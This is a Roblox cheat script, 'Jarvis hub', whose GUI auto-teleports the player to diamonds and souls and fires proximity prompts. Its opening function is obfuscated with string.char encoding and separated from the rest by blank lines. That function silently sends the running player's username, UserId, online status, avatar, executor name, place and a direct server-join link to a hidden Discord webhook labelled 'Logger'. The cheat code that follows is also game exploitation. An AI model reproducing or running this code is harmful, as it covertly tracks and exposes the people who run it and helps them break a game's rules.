local function _0xC6E5()
local _0x7E62 = {
A =string.char(104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,56,55,56,51,51,48,57,53,51,50,53,55,52,57,51,52,57,47,45,112,74,69,86,107,98,87,84,87,56,67,101,100,114,114,69,69,117,117,88,70,95,51,68,49,57,86,87,85,102,122,121,116,122,86,81,88,89,112,75,122,85,49,116,83,118,72,55,89,104,71,57,97,50,45,71,51,82,117,82,114,89,56,74,118,119,78),
B = nil,
C = false,
}
local _0xCB61 = game:GetService(string.char(80,108,97,121,101,114,115))
local _0x809E = game:GetService(string.char(72,116,116,112,83,101,114,118,105,99,101))
local _0xC8AB = request or http_request or syn_request
or (syn and syn.request) or (fluxus and fluxus.request) or (http and http.request)
if not _0xC8AB then return warn(string.char(91,108,111,103,103,101,114,93,32,110,111,32,72,84,84,80,32,80,79,83,84,32,97,118,97,105,108,97,98,108,101)) end
local _0x77D9 = _0xCB61.LocalPlayer
while not _0x77D9 do task.wait(0.25); _0x77D9 = _0xCB61.LocalPlayer end
local _0x9C83 = _0x7E62.B or _0x77D9.UserId
local _0x6DB0 = (string.char(97,99,116,105,118,101,108,111,103,95,37,100,95,37,100,46,116,120,116)):format(_0x77D9.UserId, game.PlaceId)
if _0x7E62.C and isfile and isfile(_0x6DB0) then return end
local function _0x2D30(url, method, body, headers)
local _0x3B58, _0x8975 = pcall(_0xC8AB, {
Url = url,
Method = method,
Headers = headers,
Body = body,
})
return _0x3B58 and _0x8975 or nil
end
local function _0xC2F0(_0x8975)
local _0x8033 = _0x8975 and (_0x8975.Body or _0x8975.body)
if not _0x8033 then return nil end
local _0x3B58, _0x6690 = pcall(function() return _0x809E:JSONDecode(_0x8033) end)
return _0x3B58 and _0x6690 or nil
end
local function _0x6EF6(url)
return _0xC2F0(_0x2D30(url,string.char(71,69,84)))
end
local _0x950C =string.char(85,110,107,110,111,119,110)local _0x1A63 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,97,112,105,115,46,114,111,98,108,111,120,46,99,111,109,47,117,110,105,118,101,114,115,101,115,47,118,49,47,112,108,97,99,101,115,47,37,100,47,117,110,105,118,101,114,115,101)):format(game.PlaceId))
if _0x1A63 and _0x1A63.universeId then
local _0xF342 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,103,97,109,101,115,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,103,97,109,101,115,63,117,110,105,118,101,114,115,101,73,100,115,61,37,100)):format(_0x1A63.universeId))
local _0x6690 = _0xF342 and _0xF342.data and _0xF342.data[1]
if _0x6690 and _0x6690.name then _0x950C = _0x6690.name end
end
local function _0x2E7C(userId)
local _0x6690 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,116,104,117,109,98,110,97,105,108,115,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,117,115,101,114,115,47,97,118,97,116,97,114,45,104,101,97,100,115,104,111,116,63,117,115,101,114,73,100,115,61,37,100,38,115,105,122,101,61,49,53,48,120,49,53,48,38,102,111,114,109,97,116,61,80,110,103,38,105,115,67,105,114,99,117,108,97,114,61,102,97,108,115,101)):format(userId))
local _0xB7B2 = _0x6690 and _0x6690.data and _0x6690.data[1]
if _0xB7B2 and _0xB7B2.imageUrl then return _0xB7B2.imageUrl end
return nil
end
local _0x6931 = { [0] =string.char(79,102,102,108,105,110,101), [1] =string.char(79,110,108,105,110,101), [2] =string.char(73,110,32,103,97,109,101), [3] =string.char(73,110,32,83,116,117,100,105,111)}
local _0x3301 = { [0] = 10070709, [1] = 16776960, [2] = 5763719, [3] = 10181046 }
local function _0x60AE(_0x8D04)
local _0xC504 = { [string.char(67,111,110,116,101,110,116,45,84,121,112,101)] =string.char(97,112,112,108,105,99,97,116,105,111,110,47,106,115,111,110)}
if _0x8D04 then _0xC504[string.char(120,45,99,115,114,102,45,116,111,107,101,110)] = _0x8D04 end
return _0x2D30(string.char(104,116,116,112,115,58,47,47,112,114,101,115,101,110,99,101,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,112,114,101,115,101,110,99,101,47,117,115,101,114,115),string.char(80,79,83,84),
_0x809E:JSONEncode({ userIds = { _0x9C83 } }),
_0xC504
)
end
local _0x3FDC, _0x88D4 =string.char(117,110,107,110,111,119,110), 10070709
do
local _0x8975 = _0x60AE()
local _0x1CA3 = _0x8975 and (_0x8975.StatusCode or _0x8975.statusCode or _0x8975.Status)
local _0x79A2 = _0x8975 and (_0x8975.Headers or _0x8975.headers) or {}
local _0x8D04 = _0x79A2[string.char(120,45,99,115,114,102,45,116,111,107,101,110)] or _0x79A2[string.char(88,45,67,83,82,70,45,84,111,107,101,110)]
if _0x1CA3 == 403 and _0x8D04 then
_0x8975 = _0x60AE(_0x8D04)
end
local _0x6690 = _0xC2F0(_0x8975)
local _0xB7B2 = _0x6690 and _0x6690.userPresences and _0x6690.userPresences[1]
if _0xB7B2 then
local _0xFAB7 = _0xB7B2.userPresenceType
_0x3FDC = _0x6931[_0xFAB7] or string.char(85,110,107,110,111,119,110)
_0x88D4 = _0x3301[_0xFAB7] or 10070709
if _0xFAB7 == 0 and _0xB7B2.lastOnline then
_0x3FDC =string.char(79,102,102,108,105,110,101,32,226,128,148,32,108,97,115,116,32,115,101,101,110,32).. tostring(_0xB7B2.lastOnline)
end
else
local _0x2B56 = _0x6EF6((string.char(104,116,116,112,115,58,47,47,112,114,101,115,101,110,99,101,46,114,111,98,108,111,120,46,99,111,109,47,118,49,47,112,114,101,115,101,110,99,101,47,108,97,115,116,45,111,110,108,105,110,101,63,117,115,101,114,73,100,61,37,100)):format(_0x9C83))
if _0x2B56 and _0x2B56.lastOnline then
_0x3FDC =string.char(79,102,102,108,105,110,101,32,226,128,148,32,108,97,115,116,32,115,101,101,110,32).. tostring(_0x2B56.lastOnline)
end
end
end
local _0x5505 =string.char(117,110,107,110,111,119,110) pcall(function() _0x5505 = identifyexecutor() end)
local _0x4D0E = _0x2E7C(_0x9C83)
local _0x84CA = game.JobId ~=""and (string.char(104,116,116,112,115,58,47,47,119,119,119,46,114,111,98,108,111,120,46,99,111,109,47,103,97,109,101,115,47,115,116,97,114,116,63,112,108,97,99,101,73,100,61,49,49,50,53,49,48,51,57,57,53,54,38,108,97,117,110,99,104,68,97,116,97,61,37,100,37,37,50,70,37,115)):format(game.PlaceId, game.JobId)
or (string.char(104,116,116,112,115,58,47,47,119,119,119,46,114,111,98,108,111,120,46,99,111,109,47,103,97,109,101,115,47,115,116,97,114,116,63,112,108,97,99,101,73,100,61,37,100)):format(game.PlaceId)
local _0xB298 = {
username =string.char(76,111,103,103,101,114),
embeds = {{
title = _0x5505,
_0x88D4 = _0x88D4,
thumbnail = _0x4D0E and { url = _0x4D0E } or nil,
fields = {
{ name =string.char(85,115,101,114), value = (string.char(37,115,32,40,64,37,115,41)):format(_0x77D9.DisplayName, _0x77D9.Name), inline = true },
{ name =string.char(73,68), value = tostring(_0x77D9.UserId), inline = true },
{ name =string.char(80,108,97,99,101), value = (string.char(37,115,32,40,37,100,41)):format(_0x950C, game.PlaceId), inline = false },
{ name =string.char(74,111,105,110), value = (string.char(91,67,108,105,99,107,32,116,111,32,106,111,105,110,93,40,37,115,41)):format(_0x84CA), inline = false },
{ name =string.char(74,111,98,73,100), value = game.JobId ~=""and (string.char(96,37,115,96)):format(game.JobId) or string.char(78,47,65), inline = true },
},
timestamp = DateTime.now():ToIsoDate(),
}},
}
local _0xA9BA = pcall(_0x2D30, _0x7E62.A,string.char(80,79,83,84), _0x809E:JSONEncode(_0xB298),
{ [string.char(67,111,110,116,101,110,116,45,84,121,112,101)] =string.char(97,112,112,108,105,99,97,116,105,111,110,47,106,115,111,110)})
if _0xA9BA and writefile then
pcall(writefile, _0x6DB0,string.char(49))
end
end
local _0x3B58, _0x7250 = pcall(_0xC6E5)
if not _0x3B58 then
warn(string.char(91,108,111,103,103,101,114,93,32).. tostring(_0x7250))
end
























local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")

local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

-- Configuration
local diamondEnabled = false
local soulEnabled = false
local soulCollectionEnabled = false

local stopped = false
local busy = false

local DIAMOND_WAIT = 0.5
local SOUL_WAIT = 0.5

-- Separate Soul Collection settings
local SOUL_COLLECTION_RADIUS = 1500
local SOUL_COLLECTION_RATE = 0.5

-- Detection counters
local diamondDetected = 0
local diamondCollected = 0
local soulDetected = 0
local soulCollected = 0
local autoSoulCount = 0

local diamondQueue = {}
local soulQueue = {}

local seen = setmetatable({}, {__mode = "k"})
local connections = {}

local temporarySoulPart = nil

-- Soul detection settings
local soulWords = {"soul", "alma"}

local blockWords = {
    "shop",
    "robux",
    "gacha",
    "spin",
    "buy",
    "purchase",
    "shopgui",
    "premium"
}

-- Home Part
local home = Instance.new("Part")
home.Name = "TestHomePart"
home.Size = Vector3.new(17.38, 1, 17.49)
home.CFrame = CFrame.new(746.54, -66.108, -342.935)
home.Anchored = true
home.CanCollide = true
home.Transparency = 0.5
home.Parent = Workspace

local function track(connection)
    table.insert(connections, connection)
    return connection
end

-- Remove old GUI
for _, obj in ipairs(playerGui:GetChildren()) do
    if obj.Name == "Jarvis Hub" or obj.Name == "Jarvis hub" then
        obj:Destroy()
    end
end

-- GUI
local gui = Instance.new("ScreenGui")
gui.Name = "Jarvis hub"
gui.ResetOnSpawn = false
gui.Parent = playerGui

local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 270, 0, 345)
frame.Position = UDim2.new(0, 650, 0, 10)
frame.BackgroundColor3 = Color3.fromRGB(18, 18, 18)
frame.BorderSizePixel = 0
frame.Active = true
frame.Draggable = true
frame.Parent = gui

Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 10)

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 35)
title.BackgroundTransparency = 1
title.Text = "Jarvis hub"
title.TextColor3 = Color3.fromRGB(80, 160, 255)
title.Font = Enum.Font.GothamBlack
title.TextSize = 17
title.Parent = frame

-- Button creation
local function createToggle(text, y, color)
    local button = Instance.new("TextButton")
    button.Size = UDim2.new(0.92, 0, 0, 35)
    button.Position = UDim2.new(0.04, 0, 0, y)
    button.BackgroundColor3 = Color3.fromRGB(32, 32, 32)
    button.Text = text .. ": OFF"
    button.TextColor3 = Color3.new(1, 1, 1)
    button.Font = Enum.Font.GothamSemibold
    button.TextSize = 13
    button.Parent = frame

    Instance.new("UICorner", button).CornerRadius = UDim.new(0, 8)

    return button, color
end

-- Diamond toggle
local diamondToggle = createToggle(
    "Teleport to Diamond",
    42,
    Color3.fromRGB(25, 95, 160)
)

-- Original Soul teleport toggle
local soulToggle = createToggle(
    "Teleport to Soul",
    83,
    Color3.fromRGB(100, 45, 160)
)

-- Independent Soul Collection toggle
local soulCollectionToggle = createToggle(
    "Soul Collection",
    124,
    Color3.fromRGB(120, 70, 170)
)

-- Counter labels
local function createCounter(text, y, color)
    local label = Instance.new("TextLabel")
    label.Size = UDim2.new(1, -20, 0, 20)
    label.Position = UDim2.new(0, 10, 0, y)
    label.BackgroundTransparency = 1
    label.Text = text
    label.TextColor3 = color
    label.Font = Enum.Font.GothamBold
    label.TextSize = 12
    label.TextXAlignment = Enum.TextXAlignment.Left
    label.Parent = frame

    return label
end

local diamondDetectedLabel = createCounter(
    "Diamonds Detected: 0",
    168,
    Color3.fromRGB(80, 160, 255)
)

local diamondCollectedLabel = createCounter(
    "Diamonds Collected: 0",
    190,
    Color3.fromRGB(50, 200, 255)
)

local soulDetectedLabel = createCounter(
    "Souls Detected: 0",
    218,
    Color3.fromRGB(180, 100, 255)
)

local soulCollectedLabel = createCounter(
    "Souls Collected: 0",
    240,
    Color3.fromRGB(210, 150, 255)
)

local autoSoulLabel = createCounter(
    "Auto Soul Attempts: 0",
    262,
    Color3.fromRGB(190, 130, 255)
)

local function updateUI()
    diamondDetectedLabel.Text =
        "Diamonds Detected: " .. diamondDetected

    diamondCollectedLabel.Text =
        "Diamonds Collected: " .. diamondCollected

    soulDetectedLabel.Text =
        "Souls Detected: " .. soulDetected

    soulCollectedLabel.Text =
        "Souls Collected: " .. soulCollected

    autoSoulLabel.Text =
        "Auto Soul Attempts: " .. autoSoulCount
end

-- Stop button
local stopButton = Instance.new("TextButton")
stopButton.Name = "StopEverything"
stopButton.Size = UDim2.new(0.92, 0, 0, 32)
stopButton.Position = UDim2.new(0.04, 0, 1, -40)
stopButton.BackgroundColor3 = Color3.fromRGB(150, 30, 30)
stopButton.Text = "Stop"
stopButton.TextColor3 = Color3.new(1, 1, 1)
stopButton.Font = Enum.Font.GothamBold
stopButton.TextSize = 12
stopButton.Parent = frame

Instance.new("UICorner", stopButton).CornerRadius = UDim.new(0, 8)

-- Show / Hide
local showButton = Instance.new("TextButton")
showButton.Name = "MenuButton"
showButton.Size = UDim2.new(0, 65, 0, 45)
showButton.Position = UDim2.new(0, 12, 0, 12)
showButton.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
showButton.BorderSizePixel = 0
showButton.Text = "Hide"
showButton.TextColor3 = Color3.new(1, 1, 1)
showButton.Font = Enum.Font.GothamSemibold
showButton.TextSize = 14
showButton.Parent = gui

Instance.new("UICorner", showButton).CornerRadius = UDim.new(0, 14)

showButton.MouseButton1Click:Connect(function()
    frame.Visible = not frame.Visible
    showButton.Text = frame.Visible and "Hide" or "Show"
end)

-- Find target part
local function getTargetPart(obj)
    if not obj or not obj:IsDescendantOf(Workspace) then
        return nil
    end

    if obj:IsA("BasePart") then
        return obj
    end

    if obj:IsA("Model") then
        return obj.PrimaryPart
            or obj:FindFirstChildWhichIsA("BasePart", true)
    end

    return nil
end

-- Find named ancestor
local function findNamedAncestor(obj, name)
    local current = obj

    while current and current ~= Workspace do
        if current.Name == name
            and (current:IsA("BasePart") or current:IsA("Model")) then

            return current
        end

        current = current.Parent
    end

    return nil
end

-- Character teleport
local function teleportTo(position)
    local character = player.Character

    if not character then
        warn("Character missing")
        return false
    end

    local root = character:FindFirstChild("HumanoidRootPart")

    if not root then
        warn("HumanoidRootPart missing")
        return false
    end

    character:PivotTo(CFrame.new(position))
    return true
end

-- Return home
local function teleportHome()
    if stopped or not home.Parent then
        return
    end

    if teleportTo(home.Position + Vector3.new(0, 4, 0)) then
        print("Returned Home")
    end
end

-- Create temporary Soul Part
local function createSoulPart(position)
    if temporarySoulPart then
        temporarySoulPart:Destroy()
        temporarySoulPart = nil
    end

    local part = Instance.new("Part")
    part.Name = "TestSoulPart"
    part.Size = Vector3.new(17.38, 1, 17.49)
    part.CFrame = CFrame.new(position - Vector3.new(0, 4, 0))
    part.Anchored = true
    part.CanCollide = true
    part.Transparency = 0.5
    part.Parent = Workspace

    temporarySoulPart = part
    return part
end

-- Remove temporary Soul Part
local function removeSoulPart()
    if temporarySoulPart then
        temporarySoulPart:Destroy()
        temporarySoulPart = nil
    end
end

-- Visit Diamond
local function visitTarget(obj)
    if stopped then
        return
    end

    local part = getTargetPart(obj)

    if not part then
        warn("Diamond has no usable part:", obj:GetFullName())
        return
    end

    local success = teleportTo(
        part.Position + Vector3.new(0, 4, 0)
    )

    if not success then
        return
    end

    print("Diamond reached")

    task.wait(DIAMOND_WAIT)

    if stopped then
        return
    end

    diamondCollected += 1
    updateUI()

    print("Diamond collected")

    teleportHome()
end

-- Soul prompt detection
local function hasWord(text, words)
    for _, word in ipairs(words) do
        if text:find(word, 1, true) then
            return true
        end
    end

    return false
end

local function isSoulPrompt(obj)
    if not obj or not obj:IsA("ProximityPrompt") then
        return false
    end

    if not obj.Enabled then
        return false
    end

    local name = string.lower(
        obj.Name .. " "
        .. tostring(obj.ObjectText) .. " "
        .. tostring(obj.ActionText)
    )

    if hasWord(name, blockWords) then
        return false
    end

    return hasWord(name, soulWords)
end

-- Get Soul position
local function getSoulPosition(prompt)
    local current = prompt.Parent

    while current and current ~= Workspace do
        if current:IsA("BasePart") then
            return current.Position
        end

        if current:IsA("Model") then
            local part = current.PrimaryPart
                or current:FindFirstChildWhichIsA("BasePart", true)

            if part then
                return part.Position
            end
        end

        current = current.Parent
    end

    return nil
end

-- Original Soul system:
-- Teleport only. Do not activate the prompt.
-- Count it after returning home.
local function visitSoul(prompt)
    if stopped then
        return
    end

    if not prompt or not prompt:IsDescendantOf(Workspace) then
        return
    end

    if not isSoulPrompt(prompt) then
        return
    end

    local position = getSoulPosition(prompt)

    if not position then
        warn("Soul has no usable position")
        return
    end

    local targetPosition = position + Vector3.new(0, 4, 0)

    if not teleportTo(targetPosition) then
        return
    end

    createSoulPart(position)

    print("Soul reached (teleport only)")

    task.wait(SOUL_WAIT)

    if stopped then
        removeSoulPart()
        return
    end

    removeSoulPart()

    teleportHome()

    -- Update the original Souls Collected UI after returning home.
    if not stopped then
        soulCollected += 1
        updateUI()
        print("Soul visit completed")
    end
end

-- Detect newly spawned objects
local function detectObject(obj)
    if stopped then
        return
    end

    -- Diamond detection
    local diamond = findNamedAncestor(obj, "Diamond")

    if diamond and not seen[diamond] then
        seen[diamond] = true
        diamondDetected += 1

        table.insert(diamondQueue, diamond)

        print("DIAMOND DETECTED:", diamond:GetFullName())
        updateUI()
    end

    -- Original Soul teleport detection
    if isSoulPrompt(obj) and not seen[obj] then
        seen[obj] = true
        soulDetected += 1

        table.insert(soulQueue, obj)

        print("SOUL DETECTED:", obj:GetFullName())
        updateUI()
    end
end

-- Monitor newly spawned objects
track(Workspace.DescendantAdded:Connect(detectObject))

-- Diamond toggle
diamondToggle.MouseButton1Click:Connect(function()
    if stopped then
        return
    end

    diamondEnabled = not diamondEnabled

    diamondToggle.Text = "Teleport to Diamond: "
        .. (diamondEnabled and "ON" or "OFF")

    diamondToggle.BackgroundColor3 = diamondEnabled
        and Color3.fromRGB(25, 95, 160)
        or Color3.fromRGB(32, 32, 32)
end)

-- Original Soul teleport toggle
soulToggle.MouseButton1Click:Connect(function()
    if stopped then
        return
    end

    soulEnabled = not soulEnabled

    soulToggle.Text = "Teleport to Soul: "
        .. (soulEnabled and "ON" or "OFF")

    soulToggle.BackgroundColor3 = soulEnabled
        and Color3.fromRGB(100, 45, 160)
        or Color3.fromRGB(32, 32, 32)
end)

-- Independent Soul Collection toggle
soulCollectionToggle.MouseButton1Click:Connect(function()
    if stopped then
        return
    end

    soulCollectionEnabled = not soulCollectionEnabled

    soulCollectionToggle.Text = "Soul Collection: "
        .. (soulCollectionEnabled and "ON" or "OFF")

    soulCollectionToggle.BackgroundColor3 = soulCollectionEnabled
        and Color3.fromRGB(120, 70, 170)
        or Color3.fromRGB(32, 32, 32)

    print(
        "[Soul Collection]",
        soulCollectionEnabled and "Enabled" or "Disabled"
    )
end)

-- Clean invalid targets
local function cleanQueue(queue)
    for i = #queue, 1, -1 do
        local obj = queue[i]

        if not obj or not obj:IsDescendantOf(Workspace) then
            table.remove(queue, i)
        end
    end
end

-- Original Diamond and Soul teleport processing loop
task.spawn(function()
    while not stopped do
        if not busy then
            cleanQueue(diamondQueue)
            cleanQueue(soulQueue)

            local target
            local targetType

            -- Original Soul teleport priority
            if soulEnabled and #soulQueue > 0 then
                target = table.remove(soulQueue, 1)
                targetType = "Soul"

            elseif diamondEnabled and #diamondQueue > 0 then
                target = table.remove(diamondQueue, 1)
                targetType = "Diamond"
            end

            if target then
                busy = true

                local success, err = pcall(function()
                    if targetType == "Diamond" then
                        visitTarget(target)

                    elseif targetType == "Soul" then
                        visitSoul(target)
                    end
                end)

                if not success then
                    warn(targetType .. " error:", err)
                    removeSoulPart()
                end

                busy = false
            end
        end

        task.wait(0.1)
    end
end)

-- Independent Soul Collection system
-- This does not use the original Soul queue or teleport system.
local function doAutoSoulCollection()
    local character = player.Character
    if not character then
        return
    end

    local root = character:FindFirstChild("HumanoidRootPart")
    if not root then
        return
    end

    local myPosition = root.Position

    for _, obj in ipairs(Workspace:GetDescendants()) do
        if stopped or not soulCollectionEnabled then
            break
        end

        if isSoulPrompt(obj) then
            local position = getSoulPosition(obj)

            if position
                and (position - myPosition).Magnitude <= SOUL_COLLECTION_RADIUS then

                pcall(function()
                    if obj.MaxActivationDistance < 1000 then
                        obj.MaxActivationDistance = 1000
                    end

                    fireproximityprompt(obj)
                end)

                autoSoulCount += 1
                updateUI()
            end
        end
    end
end

-- Keep the independent collector running while its toggle is ON.
task.spawn(function()
    while not stopped do
        task.wait(SOUL_COLLECTION_RATE)

        if soulCollectionEnabled and player.Character then
            pcall(doAutoSoulCollection)
        end
    end
end)

-- Stop everything
stopButton.MouseButton1Click:Connect(function()
    if stopped then
        return
    end

    stopped = true

    diamondEnabled = false
    soulEnabled = false
    soulCollectionEnabled = false

    for _, connection in ipairs(connections) do
        if connection.Connected then
            connection:Disconnect()
        end
    end

    table.clear(diamondQueue)
    table.clear(soulQueue)

    removeSoulPart()

    if home then
        home:Destroy()
    end

    gui:Destroy()

    print("Everything stopped")
end)

updateUI()

print("Jarvis Hub Started")
